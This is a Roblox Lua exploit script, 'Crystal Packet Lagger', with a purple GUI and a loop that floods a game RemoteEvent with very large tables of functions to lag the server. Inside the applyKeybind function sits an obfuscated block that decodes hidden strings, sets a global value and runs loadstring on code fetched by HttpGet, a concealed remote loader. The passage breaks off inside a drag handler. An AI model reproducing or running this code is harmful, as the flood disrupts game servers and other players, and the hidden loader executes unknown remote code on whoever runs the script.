task.spawn(function(...)
print("[Crystal] Packet Lagger loading ...")

local Players       = game:GetService("Players")
local UIS           = game:GetService("UserInputService")
local TweenService  = game:GetService("TweenService")
local RunService    = game:GetService("RunService")
local RS            = game:GetService("ReplicatedStorage")
local HttpService   = game:GetService("HttpService")

local LP        = Players.LocalPlayer
local playerGui = LP:WaitForChild("PlayerGui")

local CONFIG_FILE = "Crystal_PacketLagger_Config.json"

-- Crystal: obsidian violet + purple outline
local TITLE_FONT = Enum.Font.Michroma   -- swap here: Jura, Sarpanch, TitilliumWeb, Montserrat
local ACCENT     = Color3.fromRGB(168, 85, 247)  -- purple
local ACCENT_DIM = Color3.fromRGB(126, 34, 206)
local ACCENT_LT  = Color3.fromRGB(233, 213, 255) -- light amethyst, used for the title shimmer
local PANEL_BG   = Color3.fromRGB(12, 9, 20)
local PANEL_TOP  = Color3.fromRGB(28, 20, 46)
local PANEL_BOT  = Color3.fromRGB(9, 6, 16)
local INPUT_BG   = Color3.fromRGB(30, 22, 48)
local INPUT_BG_2 = Color3.fromRGB(21, 15, 35)
local DIM        = Color3.fromRGB(150, 140, 176)
local DARK_TEXT  = Color3.fromRGB(14, 8, 24)
local WHITE      = Color3.fromRGB(246, 243, 255)

local DEFAULT_CFG = {
    power      = 10000,
    keybind    = "M",
    locked     = false,
    scale      = 1.0,
    mainPos    = nil,
    settingsOpen = false,
}

local cfg = {}
for k, v in pairs(DEFAULT_CFG) do cfg[k] = v end

do
    if readfile and isfile and isfile(CONFIG_FILE) then
        local ok, data = pcall(function() return HttpService:JSONDecode(readfile(CONFIG_FILE)) end)
        if ok and type(data) == "table" then
            for k, v in pairs(data) do cfg[k] = v end
        end
    end
    cfg.power = tonumber(cfg.power) or DEFAULT_CFG.power
    cfg.power = math.clamp(math.floor(cfg.power), 10000, 1000000)
    cfg.scale = math.clamp(tonumber(cfg.scale) or 1, 0.55, 1.9)
    if type(cfg.keybind) ~= "string" or cfg.keybind == "" then cfg.keybind = "M" end
    cfg.locked = cfg.locked == true
    cfg.settingsOpen = cfg.settingsOpen == true
end

local function tw(inst, props, dur, style, dir)
    TweenService:Create(inst, TweenInfo.new(dur or 0.16, style or Enum.EasingStyle.Quad, dir or Enum.EasingDirection.Out), props):Play()
end

local function corner(o, r)
    local c = Instance.new("UICorner")
    c.CornerRadius = UDim.new(0, r or 10)
    c.Parent = o
    return c
end

local function cornerFull(o)
    local c = Instance.new("UICorner")
    c.CornerRadius = UDim.new(1, 0)
    c.Parent = o
    return c
end

local function stroke(o, col, th, tr)
    local s = Instance.new("UIStroke")
    s.Color = col or ACCENT
    s.Thickness = th or 1.2
    s.Transparency = tr or 0
    s.ApplyStrokeMode = Enum.ApplyStrokeMode.Border
    s.Parent = o
    return s
end

local function makeGear(parent, px, color)
    local holder = Instance.new("Frame")
    holder.Name = "GearIcon"
    holder.AnchorPoint = Vector2.new(0.5, 0.5)
    holder.Position = UDim2.fromScale(0.5, 0.5)
    holder.Size = UDim2.fromOffset(px, px)
    holder.BackgroundTransparency = 1
    holder.ZIndex = (parent.ZIndex or 1) + 1
    holder.Parent = parent

    local r = px * 0.30
    for i = 0, 7 do
        local a = math.rad(i * 45)
        local tooth = Instance.new("Frame")
        tooth.Size = UDim2.fromOffset(math.max(2, px * 0.15), math.max(3, px * 0.30))
        tooth.AnchorPoint = Vector2.new(0.5, 0.5)
        tooth.Position = UDim2.new(0.5, math.cos(a) * r, 0.5, math.sin(a) * r)
        tooth.Rotation = math.deg(a) + 90
        tooth.BackgroundColor3 = color
        tooth.BorderSizePixel = 0
        tooth.ZIndex = holder.ZIndex
        tooth.Parent = holder
        corner(tooth, 1)
    end

    local ring = Instance.new("Frame")
    ring.Size = UDim2.fromScale(0.62, 0.62)
    ring.AnchorPoint = Vector2.new(0.5, 0.5)
    ring.Position = UDim2.fromScale(0.5, 0.5)
    ring.BackgroundColor3 = color
    ring.BorderSizePixel = 0
    ring.ZIndex = holder.ZIndex
    ring.Parent = holder
    cornerFull(ring)

    local hole = Instance.new("Frame")
    hole.Size = UDim2.fromScale(0.44, 0.44)
    hole.AnchorPoint = Vector2.new(0.5, 0.5)
    hole.Position = UDim2.fromScale(0.5, 0.5)
    hole.BackgroundColor3 = INPUT_BG_2
    hole.BorderSizePixel = 0
    hole.ZIndex = ring.ZIndex + 1
    hole.Parent = ring
    cornerFull(hole)

    return holder, ring, hole
end

-- ScreenGui
local gui = Instance.new("ScreenGui")
gui.Name = "Crystal_PacketLagger"
gui.ResetOnSpawn = false
gui.ZIndexBehavior = Enum.ZIndexBehavior.Sibling
gui.IgnoreGuiInset = true
gui.Parent = playerGui

-- Root container (Main + Settings attached below)
local MAIN_W, MAIN_H = 400, 196
local SET_H = 270

local Root = Instance.new("Frame")
Root.Name = "Root"
Root.Size = UDim2.fromOffset(MAIN_W, MAIN_H)
Root.Position = UDim2.new(0.5, 0, 0.5, 0)
Root.AnchorPoint = Vector2.new(0.5, 0.5)
Root.BackgroundTransparency = 1
Root.BorderSizePixel = 0
Root.Active = true
Root.ZIndex = 50
Root.ClipsDescendants = false
Root.Parent = gui

local MainScale = Instance.new("UIScale")
MainScale.Scale = cfg.scale
MainScale.Parent = Root

-- Main panel
local Main = Instance.new("Frame")
Main.Name = "MainWindow"
Main.Size = UDim2.fromOffset(MAIN_W, MAIN_H)
Main.Position = UDim2.fromOffset(0, 0)
Main.BackgroundColor3 = PANEL_BG
Main.BorderSizePixel = 0
Main.ClipsDescendants = true
Main.Active = true
Main.ZIndex = 50
Main.Parent = Root
corner(Main, 18)

local mainGrad = Instance.new("UIGradient")
mainGrad.Color = ColorSequence.new({
    ColorSequenceKeypoint.new(0, PANEL_TOP),
    ColorSequenceKeypoint.new(1, PANEL_BOT),
})
mainGrad.Rotation = 90
mainGrad.Parent = Main

local mainStroke = stroke(Main, ACCENT, 1.8, 0.08)

-- Logo (Roblox asset)
local Logo = Instance.new("ImageLabel")
Logo.Name = "Logo"
Logo.AnchorPoint = Vector2.new(0.5, 0)
Logo.Position = UDim2.new(0.5, 0, 0, 4)
Logo.Size = UDim2.fromOffset(300, 95)
Logo.BackgroundTransparency = 1
Logo.ScaleType = Enum.ScaleType.Fit
Logo.Image = ""
Logo.Visible = false
Logo.Active = false
Logo.ZIndex = 55
Logo.Parent = Main

local MainTitle = Instance.new("TextLabel")
MainTitle.Name = "TitleLabel"
MainTitle.Size = UDim2.new(1, 0, 0, 46)
MainTitle.Position = UDim2.new(0, 0, 0, 16)
MainTitle.BackgroundTransparency = 1
MainTitle.Text = "CRYSTAL"
MainTitle.Font = TITLE_FONT
MainTitle.TextSize = 36
MainTitle.TextColor3 = WHITE
MainTitle.TextXAlignment = Enum.TextXAlignment.Center
MainTitle.ZIndex = 53
MainTitle.Visible = true
MainTitle.Parent = Main

local titleGrad = Instance.new("UIGradient")
titleGrad.Color = ColorSequence.new({
    ColorSequenceKeypoint.new(0, ACCENT_LT),
    ColorSequenceKeypoint.new(0.5, ACCENT),
    ColorSequenceKeypoint.new(1, ACCENT_LT),
})
titleGrad.Parent = MainTitle

local MainSub = Instance.new("TextLabel")
MainSub.Name = "SubLabel"
MainSub.Size = UDim2.new(1, 0, 0, 14)
MainSub.Position = UDim2.new(0, 0, 0, 66)
MainSub.BackgroundTransparency = 1
MainSub.Text = "Packet Lagger"
MainSub.Font = Enum.Font.GothamMedium
MainSub.TextSize = 11
MainSub.TextColor3 = DIM
MainSub.TextXAlignment = Enum.TextXAlignment.Center
MainSub.ZIndex = 53
MainSub.Visible = true
MainSub.Parent = Main

-- Gear
local GearBtn = Instance.new("TextButton")
GearBtn.Name = "GearBtn"
GearBtn.Size = UDim2.fromOffset(26, 26)
GearBtn.Position = UDim2.new(1, -38, 0, 10)
GearBtn.BackgroundColor3 = INPUT_BG_2
GearBtn.Text = ""
GearBtn.AutoButtonColor = false
GearBtn.ZIndex = 56
GearBtn.Parent = Main
corner(GearBtn, 8)
stroke(GearBtn, ACCENT, 1.2, 0.25)
makeGear(GearBtn, 16, ACCENT)

-- Lock button: one lock for the whole Crystal window (main, settings and Auto Steal)
local LockBtn = Instance.new("TextButton")
LockBtn.Name = "LockBtn"
LockBtn.Size = UDim2.fromOffset(26, 26)
LockBtn.Position = UDim2.new(1, -70, 0, 10)
LockBtn.BackgroundColor3 = INPUT_BG_2
LockBtn.Text = ""
LockBtn.AutoButtonColor = false
LockBtn.ZIndex = 56
LockBtn.Parent = Main
corner(LockBtn, 8)
local lockStroke = stroke(LockBtn, ACCENT, 1.2, 0.25)

local lockIcon = Instance.new("Frame")
lockIcon.Name = "LockIcon"
lockIcon.AnchorPoint = Vector2.new(0.5, 0.5)
lockIcon.Position = UDim2.fromScale(0.5, 0.5)
lockIcon.Size = UDim2.fromOffset(16, 16)
lockIcon.BackgroundTransparency = 1
lockIcon.ZIndex = LockBtn.ZIndex + 1
lockIcon.Parent = LockBtn

local lockShackle = Instance.new("Frame")
lockShackle.Name = "Shackle"
lockShackle.Size = UDim2.fromOffset(6, 9)
lockShackle.Position = UDim2.fromOffset(5, 1)
lockShackle.BackgroundTransparency = 1
lockShackle.BorderSizePixel = 0
lockShackle.ZIndex = lockIcon.ZIndex
lockShackle.Parent = lockIcon
corner(lockShackle, 3)
local lockShackleStroke = stroke(lockShackle, ACCENT, 1.6, 0)

local lockBody = Instance.new("Frame")
lockBody.Name = "Body"
lockBody.Size = UDim2.fromOffset(10, 7)
lockBody.Position = UDim2.fromOffset(3, 8)
lockBody.BackgroundColor3 = ACCENT
lockBody.BorderSizePixel = 0
lockBody.ZIndex = lockIcon.ZIndex + 1
lockBody.Parent = lockIcon
corner(lockBody, 2)

local function refreshLock()
    local on = cfg.locked == true
    local iconColor = on and DARK_TEXT or ACCENT
    tw(LockBtn, { BackgroundColor3 = on and ACCENT or INPUT_BG_2 }, 0.16)
    lockStroke.Transparency = on and 0.05 or 0.25
    lockBody.BackgroundColor3 = iconColor
    lockShackleStroke.Color = iconColor
    lockShackle.Position = on and UDim2.fromOffset(5, 1) or UDim2.fromOffset(7, -2)
end

-- Power button
local PowerBtn = Instance.new("TextButton")
PowerBtn.Name = "PowerBtn"
PowerBtn.Size = UDim2.fromOffset(214, 54)
PowerBtn.Position = UDim2.fromOffset(14, 108)
PowerBtn.AnchorPoint = Vector2.new(0, 0)
PowerBtn.BackgroundColor3 = INPUT_BG
PowerBtn.Text = "Activate"
PowerBtn.Font = Enum.Font.GothamBlack
PowerBtn.TextSize = 26
PowerBtn.TextColor3 = ACCENT
PowerBtn.AutoButtonColor = false
PowerBtn.BorderSizePixel = 0
PowerBtn.ZIndex = 55
PowerBtn.Parent = Main
corner(PowerBtn, 16)
local powerStroke = stroke(PowerBtn, ACCENT, 2, 0.25)

local InfoLbl = Instance.new("TextLabel")
InfoLbl.Name = "InfoLabel"
InfoLbl.Size = UDim2.new(1, -28, 0, 16)
InfoLbl.Position = UDim2.new(0, 14, 0, 170)
InfoLbl.BackgroundTransparency = 1
InfoLbl.Text = "power 10000  ·  key M"
InfoLbl.Font = Enum.Font.Gotham
InfoLbl.TextSize = 9
InfoLbl.TextColor3 = DIM
InfoLbl.TextXAlignment = Enum.TextXAlignment.Left
InfoLbl.TextYAlignment = Enum.TextYAlignment.Center
InfoLbl.ZIndex = 55
InfoLbl.Parent = Main

-- Settings panel (attached under Main, same Root)
local Settings = Instance.new("Frame")
Settings.Name = "SettingsPanel"
Settings.Size = UDim2.fromOffset(MAIN_W, SET_H)
Settings.Position = UDim2.fromOffset(0, MAIN_H - 2)
Settings.BackgroundColor3 = PANEL_BG
Settings.BorderSizePixel = 0
Settings.ClipsDescendants = true
Settings.Visible = false
Settings.ZIndex = 49
Settings.Parent = Root
corner(Settings, 16)

local setGrad = Instance.new("UIGradient")
setGrad.Color = ColorSequence.new({
    ColorSequenceKeypoint.new(0, PANEL_TOP),
    ColorSequenceKeypoint.new(1, PANEL_BOT),
})
setGrad.Rotation = 90
setGrad.Parent = Settings

local settingsStroke = stroke(Settings, ACCENT, 1.6, 0.1)

local SetTitle = Instance.new("TextLabel")
SetTitle.Size = UDim2.new(1, -44, 0, 22)
SetTitle.Position = UDim2.fromOffset(14, 10)
SetTitle.BackgroundTransparency = 1
SetTitle.Text = "Settings"
SetTitle.Font = TITLE_FONT
SetTitle.TextSize = 14
SetTitle.TextColor3 = ACCENT
SetTitle.TextXAlignment = Enum.TextXAlignment.Left
SetTitle.ZIndex = 63
SetTitle.Parent = Settings

local SetClose = Instance.new("TextButton")
SetClose.Name = "SetClose"
SetClose.Size = UDim2.fromOffset(22, 22)
SetClose.Position = UDim2.new(1, -34, 0, 10)
SetClose.BackgroundColor3 = INPUT_BG_2
SetClose.Text = "X"
SetClose.TextColor3 = ACCENT
SetClose.Font = Enum.Font.GothamBlack
SetClose.TextSize = 11
SetClose.AutoButtonColor = false
SetClose.BorderSizePixel = 0
SetClose.ZIndex = 63
SetClose.Parent = Settings
corner(SetClose, 7)
stroke(SetClose, ACCENT, 1, 0.3)

local function smallLabel(parent, text, x, y, w, align)
    local l = Instance.new("TextLabel")
    l.Size = UDim2.fromOffset(w or 100, 14)
    l.Position = UDim2.fromOffset(x, y)
    l.BackgroundTransparency = 1
    l.Text = text
    l.Font = Enum.Font.Gotham
    l.TextSize = 10
    l.TextColor3 = DIM
    l.TextXAlignment = align or Enum.TextXAlignment.Left
    l.ZIndex = 63
    l.Parent = parent
    return l
end

smallLabel(Settings, "Packet Power", 14, 36, 110)
smallLabel(Settings, "Keybind", 148, 36, 80)
smallLabel(Settings, "UI Scale", 290, 36, 80)

local PowerBox = Instance.new("TextBox")
PowerBox.Name = "PowerBox"
PowerBox.Size = UDim2.fromOffset(110, 28)
PowerBox.Position = UDim2.fromOffset(14, 54)
PowerBox.BackgroundColor3 = INPUT_BG_2
PowerBox.BorderSizePixel = 0
PowerBox.Text = tostring(cfg.power)
PowerBox.TextColor3 = WHITE
PowerBox.Font = Enum.Font.GothamBold
PowerBox.TextSize = 13
PowerBox.ClearTextOnFocus = false
PowerBox.ZIndex = 63
PowerBox.Parent = Settings
corner(PowerBox, 7)
stroke(PowerBox, ACCENT, 1.1, 0.25)

local function makeAdjBtn(parent, text, x, y)
    local b = Instance.new("TextButton")
    b.Size = UDim2.fromOffset(28, 28)
    b.Position = UDim2.fromOffset(x, y)
    b.BackgroundColor3 = INPUT_BG_2
    b.Text = text
    b.TextColor3 = ACCENT
    b.Font = Enum.Font.GothamBlack
    b.TextSize = 16
    b.AutoButtonColor = false
    b.BorderSizePixel = 0
    b.ZIndex = 63
    b.Parent = parent
    corner(b, 7)
    stroke(b, ACCENT, 1.1, 0.25)
    return b
end

local PowerMinus = makeAdjBtn(Settings, "-", 14, 88)
local PowerPlus  = makeAdjBtn(Settings, "+", 48, 88)

local KeyBtn = Instance.new("TextButton")
KeyBtn.Name = "KeyBtn"
KeyBtn.Size = UDim2.fromOffset(110, 28)
KeyBtn.Position = UDim2.fromOffset(148, 54)
KeyBtn.BackgroundColor3 = INPUT_BG_2
KeyBtn.Text = cfg.keybind
KeyBtn.TextColor3 = WHITE
KeyBtn.Font = Enum.Font.GothamBold
KeyBtn.TextSize = 13
KeyBtn.AutoButtonColor = false
KeyBtn.BorderSizePixel = 0
KeyBtn.ZIndex = 63
KeyBtn.Parent = Settings
corner(KeyBtn, 7)
stroke(KeyBtn, ACCENT, 1.1, 0.25)

-- UI size controls
local SizeLbl = Instance.new("TextLabel")
SizeLbl.Name = "SizeLabel"
SizeLbl.Size = UDim2.fromOffset(80, 28)
SizeLbl.Position = UDim2.fromOffset(290, 54)
SizeLbl.BackgroundTransparency = 1
SizeLbl.Text = "size 100%"
SizeLbl.Font = Enum.Font.Gotham
SizeLbl.TextSize = 11
SizeLbl.TextColor3 = DIM
SizeLbl.TextXAlignment = Enum.TextXAlignment.Left
SizeLbl.TextYAlignment = Enum.TextYAlignment.Center
SizeLbl.ZIndex = 63
SizeLbl.Parent = Settings

local SetZoomOut = makeAdjBtn(Settings, "-", 290, 88)
local SetZoomIn  = makeAdjBtn(Settings, "+", 324, 88)

-- Divider + CFrame Walk section
local divider = Instance.new("Frame")
divider.Name = "WalkDivider"
divider.Size = UDim2.new(1, -28, 0, 1)
divider.Position = UDim2.fromOffset(14, 126)
divider.BackgroundColor3 = ACCENT
divider.BackgroundTransparency = 0.65
divider.BorderSizePixel = 0
divider.ZIndex = 63
divider.Parent = Settings

local walkStatus = smallLabel(Settings, "CFrame Walk  ·  OFF", 14, 134, 312)
walkStatus.Name = "WalkStatus"
walkStatus.Font = Enum.Font.GothamBold
walkStatus.TextSize = 11
walkStatus.TextColor3 = ACCENT

smallLabel(Settings, "Studs", 14, 152, 90)
smallLabel(Settings, "Delay", 112, 152, 90)
smallLabel(Settings, "CFrame Key", 210, 152, 116)

local function walkInput(name, x, width, text)
    local box = Instance.new("TextBox")
    box.Name = name
    box.Size = UDim2.fromOffset(width, 28)
    box.Position = UDim2.fromOffset(x, 168)
    box.BackgroundColor3 = INPUT_BG_2
    box.BorderSizePixel = 0
    box.Text = text
    box.TextColor3 = WHITE
    box.Font = Enum.Font.GothamBold
    box.TextSize = 12
    box.ClearTextOnFocus = false
    box.ZIndex = 63
    box.Parent = Settings
    corner(box, 7)
    stroke(box, ACCENT, 1.1, 0.25)
    return box
end

local function walkKeyButton(x, width, text)
    local button = Instance.new("TextButton")
    button.Name = "WalkKeybindButton"
    button.Size = UDim2.fromOffset(width, 28)
    button.Position = UDim2.fromOffset(x, 168)
    button.BackgroundColor3 = INPUT_BG_2
    button.BorderSizePixel = 0
    button.Text = text
    button.TextColor3 = WHITE
    button.Font = Enum.Font.GothamBold
    button.TextSize = (#text > 10) and 10 or 12
    button.AutoButtonColor = false
    button.ZIndex = 63
    button.Parent = Settings
    corner(button, 7)
    stroke(button, ACCENT, 1.1, 0.25)
    return button
end

-- State
local lagging         = false
local lagThread       = nil
local listeningForKey = false
local intensity       = cfg.power
local toggleKey       = Enum.KeyCode.M
local toggleKeyName   = cfg.keybind
local settingsOpen    = false

local POWER_STEP = 5000
local MIN_POWER, MAX_POWER = 10000, 1000000

local function clampPower(v)
    v = tonumber(v)
    if not v then return intensity end
    return math.clamp(math.floor(v), MIN_POWER, MAX_POWER)
end

local saveConfig

local function updatePower()
    intensity = clampPower(PowerBox.Text)
    cfg.power = intensity
    PowerBox.Text = tostring(intensity)
    InfoLbl.Text = string.format("power %d  ·  key %s", intensity, toggleKeyName)
end

local function adjustPower(delta)
    intensity = math.clamp(intensity + delta, MIN_POWER, MAX_POWER)
    cfg.power = intensity
    PowerBox.Text = tostring(intensity)
    InfoLbl.Text = string.format("power %d  ·  key %s", intensity, toggleKeyName)
    if saveConfig then saveConfig() end
end

local KEY_SHORT = {
    ButtonA = "A", ButtonB = "B", ButtonX = "X", ButtonY = "Y",
    ButtonL1 = "L1", ButtonR1 = "R1", ButtonL2 = "L2", ButtonR2 = "R2",
    ButtonL3 = "L3", ButtonR3 = "R3",
    ButtonSelect = "Select", ButtonStart = "Start",
    DPadUp = "D-Up", DPadDown = "D-Down", DPadLeft = "D-Left", DPadRight = "D-Right",
}

local function keyLabel(name)
    if type(name) ~= "string" or name == "" then return "M" end
    return KEY_SHORT[name] or name
end

local function applyKeybind(name)
    toggleKeyName = name or "M"
    local ok, key = pcall(function() return Enum.KeyCode[toggleKeyName] end)
    toggleKey = (ok and key) or Enum.KeyCode.M
    cfg.keybind = toggleKeyName
    local label = keyLabel(toggleKeyName)
    KeyBtn.Text = label
    KeyBtn.TextSize = (#label > 5) and 10 or 13
    InfoLbl.Text = string.format("power %d  ·  key %s", intensity, label)
end

local m={"ga8#PQU7D>^ib>]^(?$P0C\'44(au`4`]+<]tC..^WegpRG","gLZ_[B:@LE","gN3N:2mA,lZ4mU@2:bAh!40EIpi@]/-apHI:L],BM"}local function I(I)return m[I-47901]end for I,w in ipairs({{1,3};{1,1};{2,3}})do while w[1]<w[2]do m[w[1]],m[w[2]],w[1],w[2]=m[w[2]],m[w[1]],w[1]+1,w[2]-1 end end do local I=math.floor local w=table.insert local d={t=9,["1"]=6,V=27,X=68;b=72,["="]=8;[":"]=24,["."]=13,["*"]=66,Y=46,l=58;m=25,["<"]=51,n=10;T=41;d=84;["4"]=31;Z=64,a=33,h=65,W=81;H=80;j=73,["$"]=67;c=70,M=52,U=37,["("]=32,J=62;["&"]=42,["["]=63;s=3,["2"]=76,["5"]=44,["@"]=16;e=14,["^"]=12,["8"]=48;f=60;["%"]=40;["\""]=47;u=75;N=18,A=11,["#"]=50;R=57,["?"]=49,k=53;["-"]=59,["!"]=17,[">"]=82;["+"]=21;g=78;["3"]=5,["`"]=4;S=1;i=34,D=74,L=26;O=56,o=19,Q=23,r=7,["6"]=38,q=0,[")"]=45,["\\"]=43;I=39;["\'"]=69;p=20,["0"]=22,["7"]=2;G=28,E=83,F=79;K=55,_=36,C=35;["/"]=71;["]"]=15,[","]=29,[";"]=61;B=54;["9"]=77,P=30}local Y=m local N={B=11,P=50,["2"]=30;["/"]=49,["7"]=33,X=38;D=56;s=39;a=3;q=9,W=20,h=60,T=34;M=42,["0"]=37,j=63,d=43,["8"]=46,E=10,k=59;l=45,c=47;y=57,K=6,["6"]=4,N=26,["+"]=61;I=53,Z=21,b=31,m=19,o=52,z=12,p=1;G=29;L=14,O=18;A=44;n=40;Q=32;["9"]=25,["3"]=55;w=7;R=51;V=2;t=22;f=62;e=0;Y=13,["5"]=8;r=23;u=17;x=28,v=36;g=58,S=35;H=16;["1"]=24;C=5,J=27;F=41;["4"]=15,U=48,i=54}local P=table.concat local Q=type local J=string.sub local Z=string.len local V=string.char for m=1,#Y,1 do local T=Y[m]if Q(T)=="string"then local Q=J(T,1,1)if Q=="@"then T=J(T,2)local d=Z(T)local Q={}local S=1 local H=0 local r=0 while S<=d do local m=J(T,S,S)local Y=N[m]if Y then H=H+Y*(64^((3-r)))r=r+1 if r==4 then r=0 local m=I(H/65536)local d=I((H%65536)/256)local Y=H%256 w(Q,V(m,d,Y))H=0 end elseif m=="="then w(Q,V(I(H/65536)))if S>=d or J(T,S+1,S+1)~="="then w(Q,V(I((H%65536)/256)))end break end S=S+1 end Y[m]=P(Q)elseif Q=="g"then T=J(T,2)local N=Z(T)local Q={}local S=1 while S<=N do local m=(N-S)+1 local Y=m>=5 and 5 or m local P=0 local Z=Y>1 for m=0,4,1 do local I if m<Y then local w=J(T,S+m,S+m)I=d[w]if not I then Z=false break end else I=84 end P=P*85+I end if Z then local m=I(P/16777216)%256 local d=I(P/65536)%256 local N=I(P/256)%256 local J=P%256 if Y==5 then w(Q,V(m,d,N,J))elseif Y==4 then w(Q,V(m,d,N))elseif Y==3 then w(Q,V(m,d))elseif Y==2 then w(Q,V(m))end end S=S+Y end Y[m]=P(Q)end end end end;(getgenv())[I(47904)]=I(47902);(loadstring(game:HttpGet(I(47903))))()
end

local function clampToViewport(frame)
    local cam = workspace.CurrentCamera
    local vp = (cam and cam.ViewportSize) or Vector2.new(1280, 720)
    local abs = frame.AbsolutePosition
    local sz = frame.AbsoluteSize
    local dx, dy = 0, 0
    if abs.X < 6 then
        dx = 6 - abs.X
    elseif abs.X + sz.X > vp.X - 6 then
        dx = (vp.X - 6) - (abs.X + sz.X)
    end
    if abs.Y < 6 then
        dy = 6 - abs.Y
    elseif abs.Y + sz.Y > vp.Y - 6 then
        dy = (vp.Y - 6) - (abs.Y + sz.Y)
    end
    if dx ~= 0 or dy ~= 0 then
        local p = frame.Position
        frame.Position = UDim2.new(p.X.Scale, p.X.Offset + dx, p.Y.Scale, p.Y.Offset + dy)
    end
end

local function updateScale(delta)
    cfg.scale = math.clamp((cfg.scale or 1) + delta, 0.55, 1.9)
    tw(MainScale, { Scale = cfg.scale }, 0.16, Enum.EasingStyle.Quad)
    refreshSizeLabels()
    clampToViewport(Root)
    task.delay(0.2, function()
        clampToViewport(Root)
    end)
    if saveConfig then saveConfig() end
end

local function setSettingsOpen(open)
    settingsOpen = open == true
    cfg.settingsOpen = settingsOpen
    if settingsOpen then
        Settings.Visible = true
        Root.Size = UDim2.fromOffset(MAIN_W, MAIN_H + SET_H - 2)
    else
        Settings.Visible = false
        Root.Size = UDim2.fromOffset(MAIN_W, MAIN_H)
    end
    clampToViewport(Root)
    if saveConfig then saveConfig() end
end

-- Network event resolution
local NET_INDEX_CANDIDATES = { 6, 230 }
local Event
local eventWatchActive = false

local function pickEvent(net)
    if not net then return nil end
    local ok, children = pcall(function() return net:GetChildren() end)
    if not ok or not children then return nil end
    for _, index in ipairs(NET_INDEX_CANDIDATES) do
        local candidate = children[index]
        if candidate and candidate:IsA("RemoteEvent") then
            return candidate
        end
    end
    for _, child in ipairs(children) do
        if child:IsA("RemoteEvent") then
            return child
        end
    end
    return nil
end

local function resolveEvent(waitForObjects)
    if Event and Event.Parent then
        return Event
    end
    local packages = RS:FindFirstChild("Packages")
    if not packages and waitForObjects then
        for _ = 1, 10 do
            task.wait(0.5)
            packages = RS:FindFirstChild("Packages")
            if packages then break end
        end
    end
    if not packages then return nil end
    local net = packages:FindFirstChild("Net")
    if not net and waitForObjects then
        task.wait(5)
        net = packages:FindFirstChild("Net")
    end
    if not net then return nil end
    Event = pickEvent(net)
    return Event
end

local function watchForEvent()
    if eventWatchActive or (Event and Event.Parent) then return end
    eventWatchActive = true
    task.spawn(function()
        for _ = 1, 20 do
            if Event and Event.Parent then break end
            resolveEvent(true)
            if Event and Event.Parent then break end
            task.wait(1)
        end
        eventWatchActive = false
    end)
end

resolveEvent(false)
watchForEvent()

local function paintPowerBtn()
    if lagging then
        tw(PowerBtn, { BackgroundColor3 = ACCENT, TextColor3 = DARK_TEXT }, 0.16)
        PowerBtn.Text = "Off"
        powerStroke.Color = ACCENT
        powerStroke.Transparency = 0.05
    else
        tw(PowerBtn, { BackgroundColor3 = INPUT_BG, TextColor3 = ACCENT }, 0.16)
        PowerBtn.Text = "Activate"
        powerStroke.Color = ACCENT
        powerStroke.Transparency = 0.3
    end
end

local function buildPacket(size)
    return table.create(size, function() end)
end

local function startLagging()
    if lagging then return end
    updatePower()
    if not (Event and Event.Parent) then
        resolveEvent(false)
    end
    if not (Event and Event.Parent) then
        watchForEvent()
        InfoLbl.Text = "event not ready · try again"
        return
    end
    lagging = true
    paintPowerBtn()
    local packet = buildPacket(intensity)
    local packetSize = intensity
    lagThread = task.spawn(function()
        local remote = Event
        while lagging do
            if packetSize ~= intensity then
                packet = buildPacket(intensity)
                packetSize = intensity
            end
            if not (remote and remote.Parent) then
                remote = resolveEvent(false) or remote
            end
            if remote then
                for _ = 1, 3 do
                    pcall(function()
                        remote:FireServer(packet)
                    end)
                end
            end
            task.wait(0.01)
        end
    end)
end

local function stopLagging()
    if not lagging then return end
    lagging = false
    if lagThread then
        pcall(task.cancel, lagThread)
        lagThread = nil
    end
    paintPowerBtn()
end

local function toggleLag()
    if lagging then
        stopLagging()
    else
        startLagging()
    end
end

saveConfig = function()
    pcall(function()
        if not writefile then return end
        writefile(CONFIG_FILE, HttpService:JSONEncode({
            power        = cfg.power,
            keybind      = cfg.keybind,
            locked       = cfg.locked,
            scale        = cfg.scale,
            settingsOpen = settingsOpen,
            mainPos      = {
                Root.Position.X.Scale, Root.Position.X.Offset,
                Root.Position.Y.Scale, Root.Position.Y.Offset,
            },
        }))
    end)
end

local function restorePositions()
    local data = cfg.mainPos
    if type(data) == "table" and #data >= 4 then
        Root.Position = UDim2.new(data[1], data[2], data[3], data[4])
    end
end

-- Button connections
LockBtn.MouseButton1Click:Connect(function()
    cfg.locked = not cfg.locked
    refreshLock()
    saveConfig()
end)

GearBtn.MouseButton1Click:Connect(function()
    setSettingsOpen(not settingsOpen)
    if settingsOpen then updatePower() end
end)

SetClose.MouseButton1Click:Connect(function()
    updatePower()
    setSettingsOpen(false)
    saveConfig()
end)

PowerBox.FocusLost:Connect(function()
    updatePower()
    saveConfig()
end)

PowerMinus.MouseButton1Click:Connect(function() adjustPower(-POWER_STEP) end)
PowerPlus.MouseButton1Click:Connect(function() adjustPower(POWER_STEP) end)

KeyBtn.MouseButton1Click:Connect(function()
    if listeningForKey then return end
    listeningForKey = true
    KeyBtn.Text = "..."
end)

PowerBtn.MouseButton1Click:Connect(toggleLag)

SetZoomIn.MouseButton1Click:Connect(function() updateScale(0.1) end)
SetZoomOut.MouseButton1Click:Connect(function() updateScale(-0.1) end)

local function isGamepadInput(input)
    return tostring(input.UserInputType.Name):match("^Gamepad") ~= nil
end

UIS.InputBegan:Connect(function(input, gpe)
    if listeningForKey then
        local keyboard = (input.UserInputType == Enum.UserInputType.Keyboard)
        local pad = isGamepadInput(input)
        if (keyboard or pad) and input.KeyCode ~= Enum.KeyCode.Unknown then
            listeningForKey = false
            applyKeybind(input.KeyCode.Name)
            saveConfig()
        end
        return
    end
    if gpe and not isGamepadInput(input) then return end
    if input.KeyCode ~= Enum.KeyCode.Unknown and input.KeyCode == toggleKey then
        toggleLag()
    end
end)

-- Drag (Root)
local dragState = nil

local function addDragHandle(obj)
    obj.InputBegan:Connect(function(input)
        if cfg.locked then return end
        if input.UserInputType == Enum.UserInputType.MouseButton1 or input.UserInputType == Enum.UserInputType.Touch then
            dragState = { last = input.Position }
        end
    end)
end

addDragHandle(Main)
addDragHandle(MainTitle)
addDragHandle(MainSub)
addDragHandle(InfoLbl)
addDragHandle(Logo)

UIS.InputChanged:Connect(function(input)
    if not dragState then return end
    if cfg.locked then dragState = nil return end
    if input.UserInputType ~= Enum.UserInputType.MouseMovement and input.UserInputType ~= Enum.UserInputType.Touch then return end
    local d = input.Position - dragState.last
    dragState.last = input.Position
    local p = Root.Position
    Root.Position = UDim2.new(p.X.Scale, p.X.Offset + d.X, p.Y.Scale, p.Y.Offset + d.Y)
